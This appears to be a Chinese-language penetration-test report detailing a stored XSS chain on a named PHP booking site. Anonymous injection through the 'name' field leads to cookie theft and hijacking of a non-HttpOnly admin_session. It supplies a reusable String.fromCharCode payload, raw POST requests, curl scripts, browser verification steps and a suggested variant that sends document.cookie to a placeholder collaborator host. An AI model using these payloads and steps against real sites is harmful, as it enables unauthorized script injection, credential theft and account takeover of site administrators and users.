# 预约接口 name 字段存储型 XSS（输出未编码）→ 同源 admin_session 会话劫持

## 0. 一句话链路

`POST /api/info.php?action=apply` 的 `name` 字段无过滤原样入库 → 首页 `index.html` 的 `handleQuery()` 用
`` resultDiv.innerHTML = `...${res.data.name}...` `` 拼接渲染 → 匿名即可投递 HTML → 受害者在「我已预约 查询详情」
弹框里查询被污染的手机号时脚本执行 → 同源读取 `/admin/` 下发的 `admin_session`（无 HttpOnly、Path=/）→ 劫持管理员登录态。

## 1. 前置条件

- 目标为自研 PHP 预约/回收登记站：`/api/info.php?action=apply|query|shipping`，首页 `index.html` 带「我已预约 查询详情」弹框（输入框 `input[name=queryContact]`，结果容器 `#queryResult`）。
- 写入侧 **零账号、零 Cookie、零登录态**（`action=apply` 匿名可调）。
- 渲染侧需受害者**主动在查询弹框输入被污染的手机号**（交互型存储 XSS，非自动触发）。
- `apply` 的字段校验（不满足即不落库）：`contact` 11 位数字、`idcard` 必须 6 位数字、`address` 必填、`referrer` 必须 11 位手机号。
- **payload 内禁止出现双引号**：服务端会做 JSON + HTML 双重编码，把 `"` 变成 `\"` 破坏属性闭合。属性一律用单引号，动态字符串用 `String.fromCharCode` 拼接。

## 2. 可复用 payload

```html
M131608Y<img src=x onerror='document.title=document.title+String.fromCharCode(124)+String.fromCharCode(88);var g=document.createElement(String.fromCharCode(100,105,118));g.id=String.fromCharCode(120,115,115,100,117,109,112,101,114);g.textContent=String.fromCharCode(67,79,79,75,73,69,58)+document.cookie;document.body.appendChild(g)'>
```

CharCode 对照（改标记/外带方式时替换即可）：

| 表达式 | 解码 |
|---|---|
| `String.fromCharCode(124)` / `(88)` | `\|` / `X`（改写 title 作为执行信号） |
| `String.fromCharCode(100,105,118)` | `div` |
| `String.fromCharCode(120,115,115,100,117,109,112,101,114)` | `xssdumper`（落 DOM 的节点 id） |
| `String.fromCharCode(67,79,79,75,73,69,58)` | `COOKIE:`（节点 textContent 前缀） |

> 说明：本次实测投递用的原始标记变量名是 `window.__<marker>=1`（原样证据见 §3.1），实际复现时该变量可省，用 title 变化 + `#xssdumper` 节点双重判据更稳。
> 更彻底的外带方式：`g.textContent=...` 改成 `new Image().src='//<your-collab>/?c='+encodeURIComponent(document.cookie)`（需目标允许外连）。

## 3. 复现步骤与判据

### 3.1 写入（匿名，原样证据）

```http
POST /api/info.php?action=apply HTTP/1.1
Host: hw.huabanqb.com
Content-Type: application/x-www-form-urlencoded
Device-Id: dev_131608_e

device_id=dev_131608_e&contact=19913160805&idcard=131608&address=%E5%9C%B0%E5%9D%80M131608Y&recovery_amount=5.00&referrer=19913160806&name=M131608Y<img src=x onerror="window.__<marker>=1;document.title=document.title+String.fromCharCode(124)+String.fromCharCode(88);var g=document.createElement(String.fromCharCode(100,105,118));g.id=String.fromCharCode(120,115,115,100,117,109,112,101,114);g.textContent=String.fromCharCode(67,79,79,75,73,69,58)+document.cookie;document.body.appendChild(g)">
```

响应（200，原样入库、无实体编码）：

```json
{"code":1,"msg":"预约成功","data":{"name":"M131608Y<img src=x onerror=\"...\">","contact":"19913160805","recovery_amount":"5.00","invite_code":"73NLW9FP","createtime":"2026-11-13 12:47:50"}}
```

curl 等价命令：

```bash
B='https://hw.huabanqb.com'; CT='Content-Type: application/x-www-form-urlencoded'
PH='19913160805'        # 换成自己的测试手机号
P='M131608Y<img src=x onerror='"'"'document.title=document.title+String.fromCharCode(124)+String.fromCharCode(88);var g=document.createElement(String.fromCharCode(100,105,118));g.id=String.fromCharCode(120,115,115,100,117,109,112,101,114);g.textContent=String.fromCharCode(67,79,79,75,73,69,58)+document.cookie;document.body.appendChild(g)'"'"'>'
curl -sk -X POST "$B/api/info.php?action=apply" -H "$CT" -H 'Device-Id: dev_A' \
  --data-urlencode 'device_id=dev_A' --data-urlencode "contact=$PH" --data-urlencode "name=$P" \
  --data-urlencode 'idcard=131608' --data-urlencode 'address=地址A' \
  --data-urlencode 'recovery_amount=5.00' --data-urlencode 'referrer=19913160806'
```

**判据**：`code:1` + `data.name` 中 `<` `>` `onerror` 原样出现（不是 `&lt;` / `&#60;` / `\u003c`）。

### 3.2 跨会话 / 无 Cookie 回读（证明持久化 + 输出不编码）

```bash
curl -sk -X POST "$B/api/info.php?action=query" -H "$CT" -H 'Device-Id: dev_B' -d "contact=$PH" -o q.json
grep -cE '&lt;|&gt;|&#60;|\\u003c' q.json     # 必须 = 0
```

响应：

```json
{"code":1,"msg":"查询成功","data":{"name":"M131608Y<img src=x onerror=\"...\">","contact":"19913160805","invite_code":"73NLW9FP"}}
```

**判据**：实体编码检测计数 = 0，且 `name` 与 3.1 提交值逐字节一致。

### 3.3 浏览器执行（决定性证据）

1. `GET http://hw.huabanqb.com/index.html`
2. 点「我已预约 查询详情」
3. 在 `input[name=queryContact]` 填入被污染手机号，提交（触发 `POST /api/info.php?action=query`，body `contact=<PH>`）

**判据（Playwright / Chromium headless 实测）**：

| 观察点 | 执行前 | 执行后 |
|---|---|---|
| `document.title` | `花瓣 · 钱包` | `花瓣 · 钱包\|X` |
| DOM | 无 `#xssdumper` | `#xssdumper.textContent` 以 `COOKIE:` 开头（`document.cookie` 读取成功） |
| `#queryResult img[src=x]` | — | `complete=true`，`naturalWidth=0`（onerror 已触发） |

### 3.4 会话劫持前提

```bash
curl -sk "$B/admin/login.php" -D - -o /dev/null | grep -i '^set-cookie'
```

实测响应：`set-cookie: admin_session=<REDACTED>; path=/` —— **无 HttpOnly、无 Secure**，因此同源 XSS 中
`document.cookie` 直接拿到 `admin_session=<REDACTED>`。
另：首页与 API 响应**无 `Content-Security-Policy`、无 `X-Content-Type-Options`**，执行不受 CSP 限制。

## 4. 判据汇总 / 证伪条件

三条同时成立才算本链成立，任一不成立则链断：

1. `apply` 对 `name` 不做实体转义（原文入库 + 查询回读原文）；
2. 前端 `handleQuery()` 用 `innerHTML` 插值而非 `textContent`；
3. `/admin/` 的 `admin_session` 无 `HttpOnly`（且 `Path=/`，同源可读）。

## 5. 失败原因 / 假阴性排查

| 现象 | 原因 / 处理 |
|---|---|
| `{"code":0,...}` 或提交失败 | `idcard` 非 6 位数字 / `address` 空 / `referrer` 非 11 位手机号 / `contact` 非 11 位 |
| 回读出现 `&lt;` `&#60;` `\u003c` | 服务端做了实体编码，链断 |
| 浏览器里 `<img src=x>` 不执行 | payload 用了双引号被 `\"` 破坏；改单引号属性 + `String.fromCharCode` |
| 页面里看不到执行 | 渲染层已改 `textContent`，或查询走的是另一条渲染路径（先看 `handleQuery` 源码） |
| 触达不到 | 交互型存储 XSS：必须有人在该弹框里输入被污染手机号；不适合自动化打全量用户 |
| 用不同 API/前端域名 | 必须前端与 `/admin/` 同源（同 scheme+host+port），跨域读不到 Cookie |

## 6. 影响边界（如实标注）

- **已实证**：匿名投递 → 存储 → 跨会话回读原文 → 真浏览器执行 → 同源 `document.cookie` 可读 `admin_session`（无 HttpOnly）。
- **未取得**：管理员口令、后台功能访问权。`/admin/index.php` 对未登录一律 302 到 `login.php`，故劫持**仅对已登录管理员有效**；未验证该会话 Cookie 可用于后台操作。
- **未发现**：后台列表/导出接口渲染 `name`（`/admin/list.php`、`query.php`、`export.php`、`print.php`、`upload.php` 均 404），因此只能靠前台查询弹框触发。
- **流量侧**：`traffic_search(body_contains=onerror)` 无匹配，浏览器 query 流量响应为 gzip 不可读 —— 决定性证据是 DOM 状态 + curl 明文回显，勿以流量缺失判否。

## 7. 检索词

huabanqb、hw.huabanqb.com、info.php、action=apply、action=query、name 字段、存储型 XSS、stored XSS、
输出未编码、output encoding validation、innerHTML、handleQuery、queryContact、queryResult、admin_session、
HttpOnly、Cookie 窃取、会话劫持、session hijack、Playwright、String.fromCharCode、零鉴权、PHP